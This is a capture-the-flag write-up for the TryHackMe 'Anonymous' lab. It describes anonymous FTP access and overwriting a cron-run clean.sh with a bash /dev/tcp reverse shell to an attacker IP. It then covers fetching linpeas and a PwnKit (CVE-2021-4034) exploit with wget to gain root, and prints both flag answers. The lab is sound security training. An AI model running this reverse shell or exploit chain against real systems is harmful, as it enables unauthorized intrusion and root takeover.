# Anonymous

> **Solved by:** C4PT41N.4M3R1C4.exe (SAI ABHISHITH GUDLA)  
> **Team name:** AV3NG3RS.exe  
> **Site:** [av3ng3rs-exe.vercel.app](https://av3ng3rs-exe.vercel.app/)

## Challenge Overview

|Field|Details|
|-|-|
|CTF / Event|TryHackMe|
|Category|Web|
|Difficulty|Easy|
|Points|0|
|Date solved|2026-12-19|

**Description:**

> Try to get the two flags! Root the machine and prove your understanding of the fundamentals! This is a lab machine meant for beginners. Acquiring both flags will require some basic knowledge of and privilege escalation methods.

**Provided files / links:**

* `anonymous.thm`: Target machine IP

**Hints given:** None

---

## Tools Used

* `nmap`: Port scanning and service enumeration
* `ftp`: Anonymous FTP login and file transfer
* `smbclient`: SMB share enumeration
* `exiftool`, `binwalk`, `stegseek`, `strings`: Image analysis (dead end)
* `nc`: Netcat listener for reverse shell
* `linpeas.sh`: Linux privilege escalation enumeration
* `python3`: CVE-2021-4034 exploit execution
* `wget`: File transfer to target

---

## Initial Analysis

**Command / script:**

```bash
sudo nano /etc/hosts  # Add: 10.49.147.230 anonymous.thm
nmap -sC -sV anonymous.thm -oN nmap_scan.txt
```

**Output:**

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.0.8 or later
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxrwxrwx    2 111      113          4096 Jun 04  2020 scripts [NSE: writeable]
22/tcp  open  ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)
```

**Observation:** Four open ports found. FTP allows anonymous login with writeable `scripts` directory. SMB shares available on ports 139/445.

---

## Step-by-Step Solution

### Step 1: FTP Enumeration

**What I did:** Connected to FTP anonymously and enumerated the `scripts` directory.

**Why:** Nmap showed anonymous FTP login allowed with writeable scripts directory.

**Command / script:**

```bash
ftp anonymous.thm
ls
cd scripts
get to_do.txt
get clean.sh
get removed_files.log
```

**Output:**

```
to_do.txt: "I really need to disable the anonymous login...it's really not safe"
clean.sh: Original cleanup script that checks /tmp and logs to removed_files.log
removed_files.log: Log of deleted files
```

**Clue that led to the next step:** The `clean.sh` script had `rwx` permissions for others (world-writable). It runs via cronjob every minute to clean `/tmp`.

---

### Step 2: SMB Enumeration (Dead End)

**What I did:** Enumerated SMB shares and downloaded images from `pics` share.

**Why:** SMB ports 139/445 were open, checked for useful files.

**Command / script:**

```bash
smbclient -L //anonymous.thm -N -p 139
smbclient //anonymous.thm/pics -N -p 139
get corgo2.jpg
get puppos.jpeg
```

**Output:** Two image files downloaded: `corgo2.jpg`, `puppos.jpeg`

**Clue that led to the next step:** Analyzed images with `exiftool`, `binwalk`, `stegseek`, `strings` — nothing useful. This was a rabbit hole.

---

### Step 3: FTP Reverse Shell via clean.sh

**What I did:** Modified `clean.sh` to contain a reverse shell payload, uploaded it to FTP `scripts` directory, and set up netcat listener.

**Why:** The `clean.sh` script runs every minute via cronjob as a privileged user. Since it's world-writable, we can overwrite it to execute our payload.

**Command / script:**

```bash
# On attacker machine
cp original_clean.sh clean.sh.bak
echo '#!/bin/bash
bash -c "exec bash -i &>/dev/tcp/192.168.131.1/5555 <&1"' > clean.sh

ftp anonymous.thm
cd scripts
put clean.sh

nc -lvnp 5555
```

**Output:** Reverse shell received as user `namelessone`

**Clue that led to the next step:** Got user shell. Found user flag at `/home/namelessone/user.txt`.

---

### Step 4: User Flag

**What I did:** Read user flag.

**Command / script:**

```bash
cat user.txt
```

**Output:**

```
90d6f992585815ff991e68748c414740
```

---

### Step 5: Privilege Escalation Enumeration

**What I did:** Downloaded and ran `linpeas.sh` on target machine.

**Why:** To find privilege escalation vectors.

**Command / script:**

```bash
# On attacker machine
python3 -m http.server 8000

# On target machine
wget http://192.168.131.1:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh >> linpeas.txt
```

**Output:** Linpeas revealed the system is vulnerable to **CVE-2021-4034** (PwnKit - polkit pkexec local privilege escalation).

---

### Step 6: CVE-2021-4034 Exploit

**What I did:** Downloaded Python exploit for CVE-2021-4034, transferred to target, and executed.

**Why:** Target kernel version is vulnerable to PwnKit (CVE-2021-4034).

**Command / script:**

```bash
# On attacker machine - exploit.py already prepared
python3 -m http.server 8000

# On target machine
wget http://192.168.131.1:8000/exploit.py
python3 exploit.py
```

**Output:** Root shell obtained.

---

### Step 7: Root Flag

**What I did:** Read root flag.

**Command / script:**

```bash
cd /root
cat root.txt
```

**Output:**

```
4d930091c31a622a7ed10f27999af363
```

---

## Dead Ends

|What I tried|Result|Why it failed|
|-|-|-|
|SMB image analysis (exiftool, binwalk, stegseek, strings) on corgo2.jpg and puppos.jpeg|No hidden data found|Images were decoys/rabbit holes, not part of intended path|
|Ignoring FTP file permissions initially|Wasted time enumerating SMB instead of exploiting FTP writeable script|Missed the world-writable `clean.sh` that runs via cronjob|

---

## Key Takeaways

* **File permissions matter** - The world-writable `clean.sh` in the FTP `scripts` directory was the initial foothold. Always check file permissions on accessible shares.
* **Don't get distracted by rabbit holes** - SMB images consumed significant time but were not part of the solution path.
* **Cronjobs running writable scripts** are a classic privilege escalation vector - if a script runs as root/privileged user and is writable, you can modify it for code execution.
* **Linpeas is essential** for quick privilege escalation enumeration - it immediately identified CVE-2021-4034.
* **CVE-2021-4034 (PwnKit)** - polkit pkexec vulnerability affects default installations; patch or mitigate by removing SUID bit from pkexec.

---

## Flag

```text
user: 90d6f992585815ff991e68748c414740
root: 4d930091c31a622a7ed10f27999af363
```